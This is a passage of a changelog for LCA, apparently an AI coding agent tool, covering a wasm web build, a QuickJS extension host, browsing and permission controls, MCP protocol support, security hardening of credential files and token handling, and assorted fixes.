# Changelog

Notable changes to LCA. Versions follow semantic versioning for the product;
the `lca:ext` ABI version is independent and is printed by `lca --version`.
Dates are UTC.

## [Unreleased]

### Added
- **The agent ships as a `wasm32-wasip2` component behind `lca:embed`** (gh
  #690, FR-WEB-1, NFR-11). `crates/lca-web-io` owns the `lca:embed@0.1.0` WIT
  (outside `wit/`, so the extension ABI does not move), the thread-local event
  reactor over `io.wait` (at most 256 events per wait, cancel by turn number,
  completions `Send` and abort-on-drop, `service_task` debug rule) and the
  host-backed permission, `HttpTransport` and `HostExecutor` adapters.
  `crates/lca-sdk` gains `setup` (`HostSetup`/`HostState::load`/`open`,
  `agent_config`), `Session::with_event_observer`, `close` and
  `loaded_truncated`; `lca-core::prompt` and `ImagePolicy::for_model` moved
  down so no CLI is needed. `crates/lca-web` is the headless component
  exporting `session` (`version`, `open`/resume, numbered `send` returning
  `turn_outcome_json`, `close`), emitting the `docs/headless.md` stream and
  hiding `shell`/`delegate` unless the host offers a runner. Its
  `scripted-provider` feature (off in release, so `scripted.json` never ships)
  drives the wasmtime host rows. `scripts/wasm-check.sh` no longer mistakes
  cdylibs outside `/extensions/` for extensions; `scripts/web-check.sh` builds
  and sizes the release component and runs `crates/lca-web/tests/component.rs`;
  CI's `web-check` job installs `wasmtime@50.0.5,cargo-nextest` with a 45-minute
  timeout. `FR-WEB-1`/`NFR-11` remain on the deferral list until #697 adds
  their traceability marker.
- **One whole turn runs on a single-thread runtime, proven under wasmtime on
  `wasm32-wasip2`** (gh #688). `lca_tools::rt` is the one wait seam: natively
  it re-exports Tokio unchanged (`rt/native.rs`), and on wasm it re-exports
  the single-thread executor in `rt/local.rs` (per-future wake flags, task
  map, `BTreeMap` timers with a 50 ms cap, nested `block_on` without re-polling
  a future on the stack, `spawn_local`/`LocalTask`, inline `rt::blocking`,
  `rt::fs` over `std::fs`, and `rt::checkpoint`). Every turn-path waiter now
  goes through `rt`: capability `drive`, `bridge_stream`, skills scan and
  probes, net `within`, search `off_thread`, core attachments, instructions,
  retry backoff, stream guard, live-output tick, nested provider completion,
  `drive_blocking`, the registry's three timers and the testkit pause. No std
  lock is held across a wait: `ExtensionProvider::list_models` clones its
  settings before the call and `Session::cancel` releases the state lock before
  running listeners; `Session::with_tool_ops` swaps the backend without
  replacing the freshness record. `lca-tools`, `lca-registry`, `lca-core` and
  `lca-sdk` join `scripts/web-crates.txt`, `scripts/web-test.sh` runs
  `web_backend` and `wasip2_turn` (scripted write/read/answer, cancel then
  next prompt, denied outside write, saved and reloaded grant, synchronous
  compaction completion, retry backoff, guard deadline, gitignore search,
  resume), and `ci/web/clippy.toml` refuses `block_in_place`, `Runtime::new`,
  `Handle::block_on`, `interval_at` and `blocking_recv`. Pinned by the
  `rt::local` and native rows, the nine `wasip2_turn` rows,
  `a_provider_may_read_its_settings_while_it_lists_models`,
  `a_cancel_listener_may_cancel_the_session_again` and
  `tests/regressions/688-single-thread-turn-runtime.rs`; docs
  `docs/adr/0014-async-execution-model.md` annotation,
  `docs/platform-notes.md`, `docs/testing-plan.md` §13,
  `docs/backlog-state.md`.
- **Unsupported surfaces refuse cleanly on wasm, and no-runner builds hide
  `shell`/`delegate`** (gh #687). `lca_tools` has one `platform::has_os()`
  switch that selects uninhabited unsupported backends for process and pty, an
  unsupported shell exec path, and permission-shaped refusals before any prompt
  for `process.spawn`, `pty.spawn`, `oauth_begin`, `serve-http::bind` and URL
  opening, so nothing traps or asks about a program that cannot run. `HostOps`
  and `HostExecutor` give the web backend real files and commands only through
  an embedder-supplied runner; `ToolExecutor::unavailable_builtins()` (with the
  registry's unavailable set and `Refusal::NotInThisBuild`) hides `shell`
  without a runner and `delegate` without native workers, and the over-long-line
  read note no longer points at a missing shell. Every `arboard` call moved to
  `lca-cli`'s `tui/native_clipboard.rs` with a no-OS fallback, and long searches
  call `rt::checkpoint`. Pinned by the #687 rows in `lca-tools`, `lca-core` and
  `tests/regressions/687-unsupported-surfaces-and-no-runner.rs`; docs
  `docs/platform-notes.md`, `docs/capabilities.md`,
  `docs/extension-authoring.md`, `docs/backlog-state.md`, ADR-0013/0041/0049
  annotations. `lca-tools` joins `scripts/web-crates.txt` in #688.
- **Outbound HTTP sits behind one transport trait, with awaited forms and a
  native-only hyper/rustls/proxy backend** (gh #686). `lca_tools::transport`
  defines the public `HttpTransport`/`BodySource` seam; the native backend owns
  hyper, rustls, proxying and pinned DNS, while `Capabilities` keeps grant
  matching, consent, denial records, OAuth flow hosts and the rebinding check
  above it. `net_request_async` and `net_read_body_async` are awaited and
  `Send`, sharing the blocking forms' decision, exchange, timeouts, stop flag
  and body-checkout rules. A browser transport reports `HostnameOnly`: the
  engine decides from the host spelling alone, refuses local names/literals
  and numeric labels without resolving, and the web-side rebinding loss is
  recorded in ADR-0025 and the threat model. `lca-registry` uses the same
  trait; its proxy copy and hyper/rustls/tower-service edges are gone. Pinned
  by `crates/lca-tools/tests/transport.rs`,
  `tests/regressions/686-http-transport-seam.rs`, the existing net/pinning/
  OAuth/OCI/plain-GET rows, and `both_awaited_forms_are_send`.
- **A `browse` capability approves a page, not each of its files** (gh #771,
  ADR-0062). New `lca:host/browse` interface and opt-in `browse` world:
  `open-visit` asks once for the page's host (reusing saved answers,
  `--allow-host` and "all public sites"), then the page may load files from any
  public host over HTTPS without more questions; plain HTTP is local-only, a
  public page cannot reach local addresses, rebinding and `.local` resolution
  out are refused, deny rules always win, and `seal-visit` asks before a new
  host after the page's own load. Requests run concurrently (32 at a time,
  256 total, 128 MiB untaken bodies, 64 visits), headers cross byte-exact,
  redirects are not followed, and every refusal is recorded under `browse`.
  Additive on the 0.7 line: no existing world or guest changed. Pinned by
  `crates/lca-tools/tests/browse.rs`, `crates/lca-ext-host/tests/browse.rs`,
  `the_browse_line_says_what_a_page_may_do`, and
  `tests/regressions/771-browse-capability.rs`; docs `docs/capabilities.md`,
  `docs/extension-authoring.md`, `docs/security.md`, `docs/threat-model.md`,
  `docs/usage.md`, `docs/lca-srdd.md`, `wit/CHANGELOG.md` and ADR-0062.
- **Extension host manifest controls** (gh #769 parts 2–5): a refused memory
  growth is reported with its MiB ceiling rather than a plain trap;
  `on_crash = "restart"` discards the instance and keeps the extension enabled
  up to three crashes in ten minutes; `cancel_grace_ms` lets a cancelled call
  finish and keep its state before the grace-end interrupt; `exclusive` runs
  one tool call at a time on one instance while spec discovery answers from
  declared specs. Limits now reach the manifest's ceiling (512 MiB, 1e12
  fuel). Pinned by `a_guest_that_runs_out_of_memory_is_named_and_restarted`,
  `the_third_crash_in_ten_minutes_disables_the_extension`,
  `without_the_key_one_crash_disables_as_before`,
  `a_guest_that_returns_in_time_keeps_its_state`,
  `a_guest_that_does_not_return_is_stopped_after_the_grace`,
  `two_calls_share_one_instance_one_after_the_other`,
  `the_tool_list_is_answered_while_a_call_runs`, and
  `an_extension_gets_the_limits_its_manifest_asks_for`; docs
  `docs/extension-authoring.md`, `docs/capabilities.md`, ADR-0014 addendum.
- **Installed extensions load a compiled copy once per digest** (gh #770):
  `<extensions>/<name>/compiled/<key>-<sum>.bin` is prepared at install and
  update, loaded without recompiling, ignored and replaced when damaged or
  built by another engine, and removed with the extension. The installed
  component is checked against the lockfile digest at load: a changed file is
  refused with `warning: skipping ...` and `lca ext info` prints
  `file: changed after install`. Pinned by
  `a_component_changed_after_install_is_refused`,
  `an_install_prepares_the_extension_before_the_first_start`,
  `ext_info_names_a_component_changed_after_install`,
  `a_saved_copy_loads_and_answers_like_the_original`,
  `a_damaged_copy_is_ignored_and_replaced`,
  `a_copy_for_other_engine_settings_is_not_found`,
  `saving_keeps_only_the_newest_copy`, and
  `loading_a_saved_copy_does_not_compile`; docs `docs/security.md`,
  `docs/usage.md`, ADR-0001 addendum.
- **MCP servers that speak only revision 2026-07-28 connect** (gh #767): the
  bridge probes with `server/discover` only after `initialize` is refused, sends
  the three `_meta` keys plus matching `MCP-Protocol-Version`/`Mcp-Method`/
  `Mcp-Name`/`Mcp-Param-*` headers (with argument values base64-encoded when
  needed), repeats an `input_required` call with `requestState`, reopens a
  server whose era changes mid-session, closes the HTTP connection as cancel,
  and names the connected version in `/mcp` and `lca mcp list`. Legacy servers
  see the same bytes as before. Pinned by
  `a_server_without_a_handshake_connects_and_answers_a_call`,
  `a_server_with_a_handshake_never_sees_the_new_revision`,
  `a_server_that_changed_its_era_is_opened_again`,
  `a_header_mismatch_reads_the_tools_again_once`,
  `a_question_from_the_server_ends_the_call_by_name`,
  `a_repeat_carries_the_state_and_a_new_id`,
  `a_tool_with_an_unusable_header_rule_is_left_out_and_named`,
  `cancelling_a_modern_call_closes_its_connection`,
  `a_stdio_server_without_a_handshake_works_in_one_process`,
  `a_stdio_server_that_exits_after_refusing_is_started_once_more`,
  `a_modern_server_gets_no_reply_to_its_own_request`,
  `a_stopped_request_closes_the_connection_before_the_head`,
  `a_stopped_read_closes_the_connection_of_a_silent_body`,
  `the_list_names_the_protocol_version`; docs `docs/mcp.md`, ADR-0058 addendum.
- **`webfetch` is an installable extension** (gh #779): it has a
  `catalog-next.toml` row (`min_host = "0.8.0"`), rides both publish lists, asks
  over HTTPS at once for a public `http://` address (including after a
  redirect), and tells the model it does not run JavaScript. Installed
  extensions now receive the limits their manifest asks for, up to the host
  ceilings (gh #769 part 1, needed for `webfetch`'s 1,000,000,000 fuel).
  Pinned by `webfetch_is_in_the_catalog_and_in_every_list`,
  `public_http_addresses_become_https`, `a_redirect_to_http_is_followed_over_https`,
  `the_tool_description_names_the_script_limit`, and `e2e_webfetch`'s
  `a_page_reaches_the_model_as_markdown`, `a_large_page_reaches_the_model`,
  `without_approval_the_answer_names_the_site`; docs `docs/usage.md`,
  `README.md`, `docs/extension-authoring.md`.
- **Allow all public sites with one answer, for this project or everywhere**
  (gh #777, ADR-0063). A permission question about an extension's request to a
  public website adds `p` (all public sites, in this project) and `e` (all
  public sites, everywhere); the transcript names the choice and `/grants`
  shows a removable `public sites [project]`/`[global]` row. Local names and
  addresses, deny rules, provider endpoints and `/login` still ask/refuse as
  before; the choice is per scope (format 2 stays; project files have no key).
  `/permissions allow|remove allow public-sites` (with `deny public-sites`
  naming the right form), `lca permissions list/remove`, `--allow-host
  public-sites` (one run, inherited by delegated workers), the ACP fourth
  option `allow_public_sites`, and the SDK callback decision are all covered.
  Pinned by `a_public_site_question_offers_allow_all_public_sites_for_the_project`,
  `a_public_site_question_offers_allow_all_public_sites_everywhere`,
  `the_public_sites_choice_is_kept_per_scope_and_never_read_from_project_files`,
  `the_public_sites_choice_is_removable_from_grants_permissions_and_the_cli`,
  `allow_host_public_sites_covers_public_sites_for_the_run_only`,
  `the_sdk_callback_public_sites_answer_counts_only_for_a_public_site`,
  `the_choice_covers_public_sites_in_its_scope`,
  `an_older_file_opens_and_the_format_number_stays`,
  `a_public_site_needs_no_answer_when_all_are_allowed`, `local_hosts_still_ask`,
  `a_public_name_with_a_local_address_is_still_refused`,
  `the_two_lines_appear_only_for_a_public_site`,
  `p_and_e_answer_and_other_questions_ignore_them`,
  `permissions_public_sites_commands_work_per_scope`,
  `public_sites_are_listed_and_removed_in_each_scope`,
  `the_flag_allows_public_sites_for_one_run`,
  `a_project_file_cannot_allow_public_sites`,
  `the_option_is_offered_for_public_sites_only`, and
  `a_delegated_worker_inherits_allow_host_public_sites`.
- **Permission rules can be removed from `/grants`, `/permissions`, and the
  CLI** (gh #751). Enter on a rule row in `/grants` removes that rule;
  `/permissions [session|project|global] remove allow|deny <rule>` removes one
  by its listed form or as typed (verb included, never expanding the glob); and
  `lca permissions list` / `lca permissions remove [--scope project|global]
  allow|deny <rule>` list and remove project or global rules without opening
  the interface. A missing match exits 2 on stderr and lists the rules that
  exist, leaving the store byte-identical. A bare deny is listed as its pattern
  without the legacy suffix, which now marks only a verbless allow. Pinned by
  `a_global_deny_can_be_removed_by_command`,
  `a_name_that_matches_nothing_removes_nothing`,
  `a_bare_deny_is_not_called_a_read_rule`,
  `a_rule_is_found_as_listed_and_as_typed`,
  `removing_one_rule_keeps_the_order_of_the_rest`,
  `a_row_removes_exactly_the_rule_it_stands_for`,
  `enter_on_a_rule_row_calls_the_remove_hook`,
  `lca_permissions_routes_to_the_rule_commands`, and the real-tmux
  `a_project_rule_can_be_removed_from_the_grants_view`; docs:
  `docs/usage.md`, `docs/security.md`, ADR-0039 addendum.
- **`lca session gc --dry-run`** (gh #721). Lists the hashes a sweep would
  remove and the `would remove …` summary on stderr without touching any file;
  a real sweep now prints `removed N file(s), N bytes` on stderr while stdout
  stays a plain hash list.
- **Dynamic `.js` extensions in `js-host`: trust-gated loader, JS tools/hooks/
  commands and `ctx.ui`** (gh #192 P3, ADR-0060). `js-host` now declares the
  `tool`, `tool-catalog`, `command` and `hooks` worlds and discovers single-file
  factories from project `<cwd>/.lca/extensions/js-host/*.js` (loaded only while
  live `project-trusted()` is true, never read untrusted; `/trust` loads and
  revoking unloads via the live registry rebuild) and global
  `~/.lca/private/js-host/*.js`. Manifest adds `[capabilities.fs] workspace =
  "read"`, `private = "read-write"`; additive WIT imports `trust` on
  `tool`/`tool-catalog`/`command`/`hooks` and `log` on `command` (all 24
  fixtures rebuilt; canonical pin unchanged at 1,098,642 B). Factory API
  `export default function (lca)` with `registerTool` (namespaced
  `js.<file>.<name>`, collision reports), `on` (six hook points; pre-tool
  block/replace through the real pipeline), `registerCommand` (`/js` lists and
  `/js <file>.<command> [args]` invokes through the command world with the
  dialogs extra and a root `/js` alias), `ctx.ui` mapped only to host
  `ui-dialogs`, and `lca.fs`/`lca.net` inheriting the manifest grants; `import`/
  `require`/named exports refused by name; 256 KiB source / 64-script caps and
  per-script containment (one notice + log line; handler errors are tool errors,
  never guest traps); no hot watcher (`/reload` re-reads). Guard rows
  `an_untrusted_project_never_reads_or_loads_js_files`,
  `trusting_a_project_loads_its_js_and_revoking_trust_hides_it`,
  `one_broken_js_file_disables_only_that_script`,
  `a_js_extension_tool_cannot_reach_fs_or_net_without_the_manifest_grant`,
  `a_js_tool_registration_is_namespaced_and_collisions_are_reported`,
  `a_js_slash_command_lists_and_invokes_through_the_command_world`,
  `a_js_hook_can_block_or_replace_a_tool_call_through_the_real_pipeline`,
  `js_ctx_ui_uses_host_dialogs_and_never_refuses_on_the_loop_thread` (`js-host`);
  real-pane receipt
  `a_real_pane_trusts_and_runs_a_js_extension_and_its_slash_command` (`lca-cli`).
  P4 optional parity (first-class `/name` commands, WASM re-plan, branch-scoped
  store, parallel nested calls, model access, snapshots) remains owner-decision.
- **`codemode`: sandboxed JavaScript scripts with real nested tool dispatch
  in `js-host`** (gh #192 P2, ADR-0060). `js-host` now registers `codemode`
  (raw JS `{code}` body of an async function, optional first-line `// @options`
  bounds) with only `[capabilities.tools]` granted and the always-granted `log`,
  `state` and `session-turns` imports. Scripts get `await tools.<name>(args)`
  over the real `serve_nested` path (callable gate, validation, hooks,
  permissions, approvals, redaction, `<parent>/<n>` ids, depth 8),
  `searchTools`/`describeTool`/`ALL_TOOLS` over the callable set plus active
  built-ins, `store`/`load` in `state` keyed by session id (256 KiB/key, 1 MiB
  total, committed only on script success), structured JSON or image-block
  results, `image()` validation/output through the additive `tool-result.images`
  field, and a 64-nested-call cap with partial-output + `<nested_calls>` summary
  errors. Additive WIT on the open 0.7 line: `lca:host/tools.execute-tool-rich`
  and `describe-tool`, `lca:ext/types.image-content` + `tool-result.images`, and
  the tool world's `session-turns` import; all 24 committed component fixtures
  rebuilt (only `skills` fuel re-pinned, digests unchanged). Committed fixture
  955,326 B; canonical no-code probe still `quickjs result 42` at 2,664,999 fuel;
  representative nested script (read + denied shell + redaction probe) 20,358,470 fuel vs manifest 1e9 (~2%). Guard rows
  `a_script_calls_tools_through_the_real_nested_permission_path`,
  `a_script_cannot_call_hidden_model_only_disabled_or_recursive_codemode_tools`,
  `a_tool_result_structured_content_and_image_reach_the_script`,
  `a_script_store_persists_only_on_success_and_respects_quotas`,
  `the_nested_call_cap_and_output_budget_refuse_by_name` (`js-host`); P0/P1 rows
  remain green. Still absent (P3): dynamic `.js` loader/trust,
  `registerTool`/`on`/`registerCommand`, `ctx.ui`, commands/hooks.
- **Pure JS VM surface in `js-host`** (gh #192 P1, ADR-0060). `js_probe`
  accepts `{"code": "..."}` and runs it as an async function body in one fresh
  sandboxed QuickJS VM (no `lca:host/*` grant): top-level `await`/`return`,
  `text()`, `console.*`, `exit()`, `Script completed|failed` + wall-time
  framing, deterministic syntax/throw/rejection/non-serialisable/stalled
  errors, in-VM timeouts with a measured 1,000-poll CPU budget below the host
  fuel trap, 256 MiB QuickJS heap inside manifest 512 MiB, 16 Mi-char/100k-item
  output cap, `max_output_tokens` head+tail truncation (default 10,000,
  4 chars/token), 256 KiB source cap and first-line `// @options` bounds.
  Pinned by the P1 rows (`a_codemode_script_runs_an_async_body_and_frames_its_output`,
  `an_infinite_loop_is_interrupted_and_leaves_js_host_loaded`,
  `the_vm_memory_limit_fails_inside_the_script_as_an_error`,
  `the_output_and_source_caps_refuse_by_name`,
  `a_script_error_returns_a_structured_error_and_never_unloads_the_extension`);
  rebuilt 848,593-byte P1 fixture + `fixture_current` pin (the P2 entry above
  supersedes its surface and fixture size).
- **Pinned QuickJS engine fixture for `js-host`** (gh #192 P0, ADR-0060).
  `extensions/js-host` embeds QuickJS-NG through pinned
  `rquickjs = "=0.15.0"`, builds to `wasm32-wasip2` against pinned WASI SDK
  24.0 resolved by `scripts/wasi-sdk.sh` (recorded SHA-256 per host platform,
  `.cache/wasi-sdk-24`, no build-script curl), and registers one
  capability-free `js_probe` tool (`6 * 7` -> `quickjs result 42`) with a
  committed 733,948-byte fixture and `fixture_current` pin, plus catalog,
  CI test-split and publish/unstable wiring. Pinned by
  `the_js_host_component_builds_for_wasm32_wasip2_and_links_the_tool_world`,
  `the_wasm_build_uses_the_pinned_wasi_sdk_and_never_downloads`, and
  `the_js_host_fixture_answers_its_canonical_call`. No script API, `codemode`
  tool, host capability grant or dynamic loader yet (P1-P3).
- **Containerization guide and explicit npm/Nix positions** (gh #85). New
  `docs/containerization.md` explains LCA's single static Rust binary, shows a
  minimal multi-stage Dockerfile that runs `install.sh` and its mandatory
  `artifacts.sha256` verification before copying only the binary, documents
  mounting the workspace and `~/.lca` data home as volumes, passing API keys by
  environment or mounted secret files (never baked into layers), and the
  headless/`-p`/`--mode json`/ACP vs TTY-only TUI notes. It states the owner's
  positions explicitly: npm is declined (a Node wrapper opposes the static
  binary design), and Nix packaging is declined upstream / community-driven
  with no upstream support claim. Linked from `README.md` and
  `docs/installation.md`; pinned by
  `the_containerization_guide_documents_the_static_binary_and_the_nix_position`.
- **In-TUI `/webcontrol.settings` command over host dialogs** (gh #168 slice
  3). `extensions/webcontrol` now also exports the `command` world with one
  command leaf `settings` (registered `webcontrol.settings`), declaring
  `extras["dialogs"] = "true"` so the interface runs it on the worker thread.
  The `command` world gains the additive `lca:host/credentials` import
  (host-satisfied, gated by the existing manifest namespace grant). The command
  shows a summary (view-only, auth, username, whether a password is stored),
  toggles `view_only` through the same state path as `POST /settings` so the
  page and the next guest instance agree and the server-side view-only gate
  follows, and offers turning auth off for the local user (discarding the
  browser session token). It never prompts for a password - dialog input echoes,
  so username/password setup stays on the web page and the copy says so when no
  password is stored. No new capability grant (`serve-http`, `screen`,
  `credentials` stay the manifest's list). The `webcontrol` fixture and every
  command-world fixture are rebuilt; `fixture_current` pins stay in band.
  Pinned by
  `the_webcontrol_settings_command_shows_and_toggles_view_only_through_host_dialogs`
  and `the_webcontrol_settings_command_never_prompts_for_a_password`; docs:
  `docs/usage.md`, `docs/backlog-state.md`, `docs/capabilities.md`,
  `docs/extension-authoring.md`, `docs/abi-versioning.md`, `wit/CHANGELOG.md`,
  ADR-0049 addendum.

### Removed
- **The GitHub Models preset** (gh #766): the service closed on July 30, 2026.
  A stored `github-models` profile keeps its credentials; remove it with
  `/logout`.

### Security
- **MCP sign-in checks the callback's issuer** (gh #767): when the authorization
  server advertises `authorization_response_iss_parameter_supported` or supplies
  `iss`, a callback whose `iss` differs from the metadata issuer (or lacks one
  where promised) is refused before the code reaches the token endpoint; dynamic
  registration now names `application_type: "native"`. Pinned by
  `a_callback_from_another_issuer_is_not_used`,
  `a_callback_without_iss_is_refused_when_the_server_promised_it`, and
  `a_registration_names_a_native_application`.
- **Private files are owner-only from creation and tokens stay out of guest
  hands** (gh #761). Credentials, extension state, spilled output, `mcp.json`,
  the grant store, session logs/metadata/indexes, and the staged installer now
  write through one safe helper (`0600` files and `0700` folders on Unix,
  exclusive share mode plus a protected owner-only DACL on Windows); existing
  session logs and folders tighten on listing or resume, and exports to a
  folder the user names keep the user's umask. `lca update` stages the
  installer in a random `0700` folder that removes itself, with the script
  created privately and synced before running. The wire log masks
  form-encoded bodies and `code_verifier`, masks JSON, redacts SSE, and logs
  unknown/partial bodies by length only (no refresh token in clear). The
  `serve-http` gateway strips its token from the guest's query,
  `Authorization`, `Cookie`, and `Referer`, and the shell sends
  `referrer-policy: no-referrer`. The MCP sign-in `state` is independent of
  the PKCE verifier. Pinned by
  `a_credential_file_is_private_before_it_holds_a_byte`,
  `a_failed_credential_save_leaves_no_copy`,
  `a_new_session_is_readable_by_its_owner_only`,
  `resuming_a_readable_session_tightens_it`,
  `a_form_encoded_refresh_is_masked_in_the_wire_log`,
  `half_a_json_reply_logs_only_its_length`,
  `an_extension_never_receives_the_gateway_token`,
  `an_extensions_own_token_parameter_survives`,
  `a_user_named_export_folder_keeps_the_umask`,
  `the_staged_installer_is_private`,
  `the_mcp_sign_in_address_does_not_carry_the_verifier`,
  `two_writers_never_share_a_temp_file`, and the Windows owner-only rows;
  docs: `docs/session-log-format.md`, `docs/platform-notes.md`,
  `docs/capabilities.md`, `docs/security.md`, `docs/lca-srdd.md`, and the
  ADR-0049 addendum.

### Changed
- **The `--mode json` event envelope moved out of `lca-cli` into `lca_protocol::envelope`** (gh #689): one mapping turns a `TurnEvent` into the documented rows, so `--mode json`, RPC mode and the web SDK deliver the same stream. `HeadlessSink` keeps the writer, the `json` gate, the text-mode answer and the `truncated_session` context; the bytes on stdout are unchanged and pinned by `tests/golden/headless-envelope.jsonl`. The mapping covers all 18 events (`RetryScheduled` stays two rows, `error` then `retry-scheduled`), `turn_outcome_json` shares the six usage fields with the `usage` row, and `stop_reason_name` moved with it. The event-table drift guard and regression 426 read the new source. Pinned by `crates/lca-protocol/tests/envelope.rs`, `every_event_kind_matches_the_golden_stream`, `text_mode_writes_no_rows`, `tests/regressions/689-headless-envelope-moved.rs`; docs `docs/headless.md`, `docs/backlog-state.md`.
- **The portable crates run their own tests on `wasm32-wasip2`** (gh #685): `lca-protocol` exposes `instance_id()` (the process id natively, one drawn fixed value on wasm) and `temp_root()` (`$TMPDIR`, then `$HOME/.lca/tmp`, then `/tmp`), and every production call that named a temp file or hashed a process id uses them instead of the std calls that trap on wasm. `scripts/web-test.sh` runs the portable suites under wasmtime in the `web-check` CI job, and `ci/web/clippy.toml` refuses new calls that compile and then trap. `GrantStore` saves without a lock when the filesystem answers `Unsupported`.
- **The portable crates keep type-checking for `wasm32-wasip2`** (gh #684):
  the workspace `tokio` base is the wasm-safe feature set (`sync`, `macros`,
  `io-util`, `rt`, `time`), native crates add extra features and native-only
  dependencies (`hyper`, `rustls`, `arboard`, `lca-ext-host`, `tokio-rustls`)
  in `[target.'cfg(not(target_arch = "wasm32"))'.dependencies]`, and
  `proptest` drops its default `fork`/`timeout` features. The architecture test
  now sees target-gated and renamed dependencies, and the new `web-check` CI
  job runs `scripts/web-check.sh` over the ten portable crates in
  `scripts/web-crates.txt`. Pinned by
  `a_dependency_in_a_target_table_is_still_an_edge`,
  `a_renamed_dependency_is_reported_by_its_real_name`,
  `the_workspace_tokio_base_is_the_wasm_safe_feature_set`,
  `the_workspace_proptest_dependency_has_no_fork_or_timeout`, and
  `the_web_check_job_exists_and_checks_the_portable_crates`; docs
  `docs/platform-notes.md`, `docs/testing-plan.md`, `CONTRIBUTING.md`.
- **A proxy variable set to a value LCA cannot use now stops the request and
  names the variable instead of silently connecting directly** (gh #733). This
  covers `https://` and SOCKS proxies, unknown schemes, malformed addresses and
  ports, and unencoded `?`/`#`/`/` in credentials, across the `net` client and
  the extension registry (`lca ext install`, catalogs, the update check and the
  installer download). `NO_PROXY` still bypasses, and `NO_PROXY=*` keeps every
  request direct; `lca doctor` prints the proxy for each scheme and the bypass
  list. `docs/environment-variables.md` documents the accepted forms.
- The `/settings` row "Cache warming" is gone: it never did anything. A config
  that sets `cache.warming = "idle"` still loads and says so at start-up
  (gh #752).
- Extension versions are now real pins: a published version never changes, and
  twelve first-party extensions have new versions (gh #749).
- **A server's `Retry-After` longer than `provider.retry_max_delay_ms` now ends
  the turn at once and names the time** (gh #750), instead of retrying after
  the shortened maximum and failing later. `provider.retry_max_delay_ms = 0`
  means no maximum and follows the server as told (gh #52). Pinned by
  `a_retry_after_past_the_maximum_fails_at_once_and_names_the_time` and
  `a_maximum_of_zero_waits_as_long_as_the_server_says`; docs:
  `docs/configuration.md`, `docs/lca-srdd.md` (FR-CORE-6), `docs/flows.md`.

### Fixed
- **A permission grant is saved on a file system without file locks, such as some network mounts. Before, every save there failed (gh #685).**
- **An RPC line that is not valid UTF-8 gets a parse error instead of ending
  the session** (gh #743): the next valid line runs, idle or during a turn.
- **Concurrent session listings and forks no longer collide on one temporary
  `index.tmp` name** (gh #743): each write uses its own temp name, and a
  listing or fork still succeeds when `index.json` cannot be replaced.
- **Extension handles belong to the call that created them** (gh #743): an
  overlapping call's crash no longer closes another call's response, and a
  handle opened after a sibling finished still belongs to its own call.
- **A large PTY write returns how many bytes the terminal accepted** (gh #743),
  after at most one second, instead of failing after sending part; a kill
  during the wait lands at once, and sending the rest delivers every byte once.
- **`webfetch` reads pages up to 1 MiB again, and no longer uses a GPL library**
  (gh #776). It converts with Apache-2.0 `htmd` (custom table handler keeps
  every `th`/`td` cell, code blocks stay code, nesting capped before the
  converter recurses), ships the manifest's 1,000,000,000 fuel limit, and the
  licence check now covers every crate of the workspace (`--workspace` in both
  workflow steps). Pinned by `the_shipped_limit_covers_the_largest_page`,
  `the_licence_check_covers_the_extensions`, `row_labels_and_values_stay_in_the_table`,
  `a_layout_table_becomes_text`, `code_blocks_hold_only_code`,
  `tables_lists_and_code_become_markdown`, `a_deeply_nested_page_still_gives_its_text`.
- **`/reload` now stops the old MCP servers and waits for their processes to
  exit before starting the new ones** (gh #736), so repeated reloads keep one
  process per configured server and a fixed-port server is available again. A
  failed reload restarts the old set; the trust hook reads the current registry
  rather than the launch one.
- **The MCP client now sends `MCP-Protocol-Version` after `initialize`, answers
  server `ping` requests instead of mistaking them for replies, refuses other
  server requests with `-32601`, and reads every page of a tool or template list
  up to 50 pages** (gh #734). `/mcp` and `lca mcp list` note a cut list or an
  unknown negotiated version; the guest client in `mcp-server` (0.2.1) follows
  the same shared rules.
- **OpenAI-compatible streams whose tool calls end with `finish_reason: "stop"`,
  repeat the call id and name on every fragment, or send arguments as a JSON
  object now run instead of being refused** (gh #735). A `stop` is judged only
  when the stream ends, so a proxy that sends `stop` after every chunk neither
  closes a call early nor loses a fragment; cut arguments still refuse the
  batch, and two calls at one index both close.
- **Percent-encoded proxy passwords are decoded before they are sent**
  (gh #733): `user:p%40ss` authenticates as `user:p@ss`, a username without a
  colon is sent as `user:`, and a `%` without two hex digits stays. Plain-http
  targets now receive `Proxy-Authorization` too, marked sensitive; credentials
  never appear in errors, logs, `Debug` output or `lca doctor`.
- **Two LCA processes no longer sign each other out when renewing one login**
  (gh #722). Renewal takes a short claim written into the credential store
  (`refresh-claim`, 15 seconds, renewed before each attempt), so one process
  renews and the others wait for its result instead of replaying a single-use
  refresh token; a refusal is checked against the store before a login is
  deleted, an abandoned claim expires, and cancelling the wait deletes
  nothing. `lca_subscription::refresh_once`, `purge_if_unchanged` and
  `wait_sliced` carry it for the kit and for `anthropic`, `kimi-coding` and
  `antigravity`; MCP sign-ins share the claim and logout removes it.
  Pinned by `a_claim_from_the_future_counts_as_free`,
  `only_the_owner_releases_a_claim`,
  `a_store_that_refuses_the_claim_does_not_block_the_renewal`,
  `waiting_ends_after_twenty_seconds`,
  `two_processes_renewing_at_once_send_the_refresh_token_once`,
  `a_rejected_refresh_keeps_a_login_another_process_renewed`,
  `a_revoked_login_is_still_cleared`, `an_abandoned_claim_expires`, and
  `two_processes_renewing_at_once_both_stay_signed_in`.
- **MCP sign-in survives renewals without a repeated refresh token and a token
  server outage** (gh #723). A renewal answer that omits `refresh_token` keeps
  the stored one, so three token lifetimes pass without a new sign-in; an
  unreachable token server leaves a still-valid access token usable with one
  early attempt per token; an expired token with a dead server says the sign-in
  expired and could not be renewed, names `/mcp login <name>`, and keeps the
  login; `400 invalid_grant`, `401` and `403` end the login (a `503` that
  mentions `invalid_grant` does not), unless another process renewed the login
  meanwhile; error text carries only the parsed error code and description, cut
  at 200 characters. `lca_protocol::oauth` now owns the shared refusal verdicts
  and the typed `TokenFailure`. Pinned by
  `a_renewal_without_a_refresh_token_keeps_the_stored_one`,
  `a_503_that_mentions_invalid_grant_keeps_the_login`, `the_verdict_table`,
  `a_failure_text_never_contains_the_reply_body`, `a_long_description_is_cut`,
  `a_renewal_that_rotates_replaces_the_stored_token`,
  `an_unreachable_token_server_does_not_fail_a_valid_token`,
  `one_early_renewal_is_tried_per_token`,
  `an_expired_token_and_a_dead_token_server_name_both`, and
  `a_refused_renewal_keeps_a_login_another_process_renewed`.
- **`--approve` and session trust now load the project's files** (gh #716).
  `--approve`, `trust.default_project = "always"` and the interface's "Trust
  this session only" load the same `AGENTS.md`, skills, prompts, themes,
  `mcp.json` and project extensions as stored trust, writing nothing; the run
